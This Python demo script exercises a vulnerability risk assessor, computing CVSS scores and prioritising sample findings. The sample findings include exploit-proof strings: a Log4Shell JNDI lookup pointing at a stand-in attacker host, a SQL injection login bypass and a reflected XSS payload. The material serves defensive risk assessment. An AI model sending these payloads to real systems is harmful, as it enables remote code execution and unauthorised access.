#!/usr/bin/env python3
"""
Risk Assessor Demo
Demonstrates the CVSS calculation and risk prioritization functionality.
"""

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from src.services.vulnerability.risk_assessor import (
    RiskAssessor, RiskContext, CVSSMetrics
)
from src.core.interfaces.data_models import (
    SecurityFinding, Severity, FindingType
)


def main():
    """Demonstrate risk assessor functionality."""
    print("=== Risk Assessor Demo ===\n")
    
    # Initialize risk assessor
    risk_assessor = RiskAssessor()
    
    # Demo 1: CVSS Score Calculation
    print("1. CVSS Score Calculation")
    print("-" * 30)
    
    # CVSS v3.1 vector for a critical vulnerability
    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
    print(f"CVSS Vector: {cvss_vector}")
    
    assessment = risk_assessor.calculate_cvss_score(cvss_vector)
    print(f"Base Score: {assessment.base_score}")
    print(f"Risk Level: {assessment.risk_level}")
    print(f"Exploitability Score: {assessment.exploitability_score:.2f}")
    print(f"Impact Score: {assessment.impact_score:.2f}")
    print()
    
    # Demo 2: Security Finding Risk Assessment
    print("2. Security Finding Risk Assessment")
    print("-" * 40)
    
    # Create sample security findings
    findings = [
        SecurityFinding(
            id="CVE-2021-44228",
            title="Apache Log4j Remote Code Execution",
            description="Apache Log4j2 <=2.14.1 JNDI features do not protect against attacker controlled LDAP and other JNDI related endpoints.",
            severity=Severity.CRITICAL,
            finding_type=FindingType.VULNERABILITY,
            cvss_score=9.8,
            affected_assets=["web-server-1", "app-server-2"],
            exploit_proof="${jndi:ldap://attacker.com/exploit}",
            remediation="Upgrade to Log4j 2.15.0 or later",
            references=["https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-44228"],
            module_source="nuclei_scanner"
        ),
        SecurityFinding(
            id="SQL-INJ-001",
            title="SQL Injection in Login Form",
            description="The login form is vulnerable to SQL injection attacks",
            severity=Severity.HIGH,
            finding_type=FindingType.VULNERABILITY,
            cvss_score=8.5,
            affected_assets=["web-server-1"],
            exploit_proof="' OR 1=1 --",
            remediation="Use parameterized queries",
            references=["https://owasp.org/www-community/attacks/SQL_Injection"],
            module_source="web_scanner"
        ),
        SecurityFinding(
            id="XSS-001",
            title="Reflected Cross-Site Scripting",
            description="User input is reflected without proper sanitization",
            severity=Severity.MEDIUM,
            finding_type=FindingType.VULNERABILITY,
            cvss_score=6.1,
            affected_assets=["web-server-1"],
            exploit_proof="<script>alert('XSS')</script>",
            remediation="Implement proper input validation and output encoding",
            references=["https://owasp.org/www-community/attacks/xss/"],
            module_source="web_scanner"
        ),
        SecurityFinding(
            id="INFO-001",
            title="Server Version Disclosure",
            description="Web server version information is disclosed in HTTP headers",
            severity=Severity.LOW,
            finding_type=FindingType.INFORMATION_DISCLOSURE,
            cvss_score=3.1,
            affected_assets=["web-server-1"],
            remediation="Configure server to hide version information",
            references=["https://owasp.org/www-project-web-security-testing-guide/"],
            module_source="info_scanner"
        )
    ]
    
    # Create risk contexts for different environments
    contexts = [
        RiskContext(
            asset_criticality="critical",
            internet_facing=True,
            has_compensating_controls=False,
            patch_management_level="poor",
            business_impact="critical",
            data_sensitivity="restricted"
        ),
        RiskContext(
            asset_criticality="high",
            internet_facing=True,
            has_compensating_controls=False,
            patch_management_level="fair",
            business_impact="high",
            data_sensitivity="confidential"
        ),
        RiskContext(
            asset_criticality="medium",
            internet_facing=True,
            has_compensating_controls=True,
            patch_management_level="good",
            business_impact="medium",
            data_sensitivity="internal"
        ),
        RiskContext(
            asset_criticality="low",
            internet_facing=False,
            has_compensating_controls=True,
            patch_management_level="excellent",
            business_impact="low",
            data_sensitivity="public"
        )
    ]
    
    # Prioritize findings
    prioritized = risk_assessor.prioritize_findings(findings, contexts)
    
    print("Prioritized Findings (by risk priority):")
    print("=" * 50)
    for i, (finding, assessment) in enumerate(prioritized, 1):
        print(f"{i}. {finding.title}")
        print(f"   ID: {finding.id}")
        print(f"   Base Score: {assessment.base_score}")
        print(f"   Environmental Score: {assessment.environmental_score}")
        print(f"   Overall Score: {assessment.overall_score}")
        print(f"   Risk Level: {assessment.risk_level}")
        print(f"   Priority Score: {assessment.priority_score:.2f}")
        print(f"   Exploitability: {assessment.exploitability_score:.2f}")
        print(f"   Impact: {assessment.impact_score:.2f}")
        print(f"   Recommendations: {', '.join(assessment.recommendations[:2])}")
        print()
    
    # Demo 3: Risk Matrix Generation
    print("3. Risk Matrix Generation")
    print("-" * 30)
    
    risk_matrix = risk_assessor.generate_risk_matrix(findings, contexts)
    
    print("Risk Matrix Statistics:")
    stats = risk_matrix["statistics"]
    print(f"Total Findings: {stats['total_findings']}")
    print(f"Average Priority: {stats['average_priority']:.2f}")
    print(f"High Priority Count: {stats['high_priority_count']}")
    print(f"Critical Findings: {stats['critical_findings']}")
    print(f"Exploitable Findings: {stats['exploitable_findings']}")
    print()
    
    # Demo 4: Portfolio Risk Analysis
    print("4. Portfolio Risk Analysis")
    print("-" * 35)
    
    # Create mock exercise results
    from src.core.interfaces.data_models import ExerciseResult, TargetConfig, ExerciseStatus
    
    target_config = TargetConfig(
        id="target-001",
        name="Demo Target",
        domain="example.com",
        authorized_by="Security Team",
        authorization_document="/path/to/authorization.pdf"
    )
    
    exercise_result = ExerciseResult(
        exercise_id="exercise-001",
        target_config=target_config,
        findings=findings,
        status=ExerciseStatus.COMPLETED
    )
    
    portfolio_risk = risk_assessor.calculate_portfolio_risk([exercise_result])
    
    print("Portfolio Risk Summary:")
    print(f"Total Risk Score: {portfolio_risk['total_risk_score']}")
    print(f"Maximum Risk Score: {portfolio_risk['maximum_risk_score']}")
    print(f"Total Findings: {portfolio_risk['total_findings']}")
    print(f"High Priority Findings: {portfolio_risk['high_priority_findings']}")
    
    print("\nSeverity Distribution:")
    for severity, count in portfolio_risk['severity_distribution'].items():
        print(f"  {severity.title()}: {count}")
    
    print("\nRecommendations:")
    for rec in portfolio_risk['recommendations']:
        print(f"  • {rec}")
    
    print("\n=== Demo Complete ===")


if __name__ == "__main__":
    main()